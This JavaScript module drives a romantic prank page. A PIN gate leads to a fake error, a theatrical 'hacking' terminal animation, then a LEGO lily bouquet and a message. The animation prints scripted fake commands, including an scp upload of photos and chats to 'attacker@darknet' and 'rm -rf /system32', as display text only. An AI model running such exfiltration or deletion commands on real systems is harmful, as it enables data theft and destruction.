// login (old gate) -> fake "error" -> fake hack -> black -> LEGO lily bouquet -> the room
import { CONFIG } from './config.js';
import { intro as TX } from './texts.js';
import { loadLily, showLily } from './lily.js';
const $ = id => document.getElementById(id), sleep = ms => new Promise(r => setTimeout(r, ms));

let ac = null;
const au = () => { try { ac = ac || new (window.AudioContext || window.webkitAudioContext)(); if (ac.state === 'suspended') ac.resume(); } catch (e) { } return ac; };
function beep(f, d = .1, type = 'sine', v = .05, when = 0) { const c = au(); if (!c) return; const o = c.createOscillator(), g = c.createGain(), t = c.currentTime + when; o.type = type; o.frequency.value = f; g.gain.setValueAtTime(v, t); g.gain.exponentialRampToValueAtTime(.0001, t + d); o.connect(g); g.connect(c.destination); o.start(t); o.stop(t + d + .02); }
function noise(d = .2, v = .08) { const c = au(); if (!c) return; const n = c.sampleRate * d, b = c.createBuffer(1, n, c.sampleRate), a = b.getChannelData(0); for (let i = 0; i < n; i++) a[i] = (Math.random() * 2 - 1) * (1 - i / n); const s = c.createBufferSource(), g = c.createGain(); s.buffer = b; g.gain.value = v; s.connect(g); g.connect(c.destination); s.start(); }
function drone(d = 6) { const c = au(); if (!c) return; const o = c.createOscillator(), g = c.createGain(), t = c.currentTime; o.type = 'sawtooth'; o.frequency.setValueAtTime(55, t); o.frequency.linearRampToValueAtTime(38, t + d); g.gain.setValueAtTime(.0001, t); g.gain.linearRampToValueAtTime(.06, t + 1); g.gain.linearRampToValueAtTime(.0001, t + d); o.connect(g); g.connect(c.destination); o.start(t); o.stop(t + d); }

const HEX = n => Array.from({ length: n }, () => Math.floor(Math.random() * 256).toString(16).padStart(2, '0')).join(' ');
const LINES = [
  ['sys', 'connection attempt from 185.220.101.47 ......... [OK]'], ['sys', 'tor relay chain established (3 hops)'], ['sys', 'bypassing firewall ...'], ['bar', 'firewall'], ['bad', '[!!] FIREWALL BREACHED'],
  ['sys', 'root@unknown:~# whoami'], ['sys', 'root'], ['sys', 'root@unknown:~# ls /home/ratoogti/'], ['sys', 'Photos/   Chats/   Voice_notes/   Memories/   Secrets/'],
  ['sys', 'root@unknown:~# scp -r Photos/ Chats/ attacker@darknet:/dump'], ['bar', 'Photos/'], ['bar', 'Chats/'], ['bar', 'Voice_notes/'],
  ['hex', ''], ['hex', ''], ['bad', '[!!] تم اختراق الحساب — رتوجتي'], ['sys', 'disabling antivirus .......... done'], ['sys', 'injecting payload 0x4c4f5645 ...'], ['hex', ''],
  ['bad', '[!!] UNAUTHORIZED ACCESS DETECTED'], ['sys', 'reading messages ... 12,847 found'], ['sys', 'reading photos ... 2,031 found'], ['bar', 'Secrets/'], ['hex', ''],
  ['bad', '[!!] SYSTEM FILES CORRUPTED'], ['sys', 'rm -rf /system32 ......'], ['bar', 'system32'], ['hex', ''], ['bad', '[!!] CRITICAL FAILURE  — kernel panic'], ['sys', 'connection lost'],
];

export async function runIntro({ music, hook, done }) {
  $('gs').textContent = TX.lockHint; document.querySelector('#gate h2').textContent = TX.lockTitle; const G = $('gate'), L = $('lock'), dots = [...document.querySelectorAll('#gd i')], sub = $('gs'); let v = '', busy = 0;
  const draw = () => dots.forEach((d, i) => d.classList.toggle('f', i < v.length));
  const lilyP = loadLily('assets/media/lily.bin').catch(() => null);          // preload quietly
  const press = k => {
    if (busy) return; au(); music.prime && music.prime();
    if (k === 'x') { v = v.slice(0, -1); draw(); return; } if (v.length >= 4) return;
    v += k; beep(520 + v.length * 60, .06, 'sine', .04); draw(); if (v.length === 4) setTimeout(check, 180);
  };
  $('kp').onclick = e => { const b = e.target.closest('[data-n]'); if (b) press(b.dataset.n); };
  addEventListener('keydown', e => { if (!$('gate')) return; if (/^[0-9]$/.test(e.key)) press(e.key); else if (e.key === 'Backspace') press('x'); });

  async function check() {
    busy = 1;
    if (v !== CONFIG.gateCode) {
      hook('🔒 رمز غلط في البوابة: ' + v); L.classList.remove('bad'); void L.offsetWidth; L.classList.add('bad'); sub.textContent = TX.wrongCode; beep(150, .25, 'sawtooth', .05);
      await sleep(550); v = ''; draw(); busy = 0; return;
    }
    hook('🔐 رتوجتي دخلت الرمز الصح، بدأ المقلب');
    L.classList.add('open'); sub.textContent = TX.welcome; [659, 784, 988, 1318].forEach((q, i) => beep(q, .35, 'sine', .06, i * .11));
    await sleep(1400); sub.innerHTML = TX.loggingIn + '<span class="ld"></span>'; await sleep(2300);
    await fakeError(); await hack(); await blackout(); await bouquet();
  }

  async function fakeError() {
    const E = $('err'); E.classList.add('on'); beep(220, .35, 'square', .05); beep(180, .35, 'square', .05, .2);
    await sleep(2200); document.body.classList.add('flick'); noise(.5, .12); await sleep(650);
  }

  async function hack() {
    const H = $('hack'), P = $('hk'); G.style.display = 'none'; $('err').classList.remove('on'); document.body.classList.remove('flick'); H.classList.add('on'); drone(9);
    hook('💀 المقلب: شاشة الاختراق شغالة');
    const sirenT = setInterval(() => { beep(880, .18, 'square', .03); beep(660, .18, 'square', .03, .2); }, 900);
    const out = t => { const d = document.createElement('div'); d.className = 'hl'; d.innerHTML = t; P.appendChild(d); while (P.children.length > 60) P.firstChild.remove(); P.scrollTop = P.scrollHeight; return d; };
    for (const [k, t] of LINES) {
      if (k === 'sys') out(t); else if (k === 'bad') { out('<b class="rd">' + t + '</b>'); noise(.12, .1); H.classList.add('glitch'); setTimeout(() => H.classList.remove('glitch'), 260); }
      else if (k === 'hex') out('<span class="dm">' + HEX(16) + '  ' + HEX(10) + '</span>');
      else if (k === 'bar') { const d = out(''); for (let p = 0; p <= 100; p += 8 + Math.random() * 14) { const q = Math.min(100, Math.round(p)); d.textContent = `${t.padEnd(12)} [${'#'.repeat(q / 5 | 0).padEnd(20, '.')}] ${q}%`; beep(900 + q * 4, .02, 'square', .015); await sleep(30 + Math.random() * 50); } d.textContent = `${t.padEnd(12)} [${'#'.repeat(20)}] 100%`; }
      await sleep(k === 'hex' ? 60 : 110 + Math.random() * 170);
      if (Math.random() < .12) { H.classList.add('glitch'); setTimeout(() => H.classList.remove('glitch'), 180); noise(.08, .08); }
    }
    out('<b class="rd">SYSTEM HALTED</b>'); H.classList.add('glitch'); noise(.6, .18); await sleep(1100); clearInterval(sirenT);
  }

  async function blackout() { $('hack').classList.remove('on', 'glitch'); document.body.classList.remove('flick'); $('hack').style.display = 'none'; await sleep(1700); }

  async function bouquet() {
    const W = $('lilyw'), cap = $('lcap'); W.classList.add('on'); const data = await lilyP;
    music.bgStart && music.bgStart(); hook('💐 باقة الزهور ظهرت وبدأت الأغنية');
    let lily = null; if (data) lily = showLily($('lilyc'), data, { buildSecs: 6.5 });
    await sleep(500); W.classList.add('vis');
    await sleep(7200); cap.innerHTML = '<span>' + TX.prank1 + '</span>'; cap.classList.add('on'); await sleep(2800);
    cap.classList.remove('on'); await sleep(700); cap.innerHTML = '<span>' + TX.finalLine + '<br><small>' + TX.finalFrom + '</small></span>'; cap.classList.add('on'); await sleep(4200);
    W.classList.remove('vis'); await sleep(1300); lily && lily.stop(); W.remove(); $('gate').remove(); $('hack').remove(); $('err').remove();
    done();
  }
}
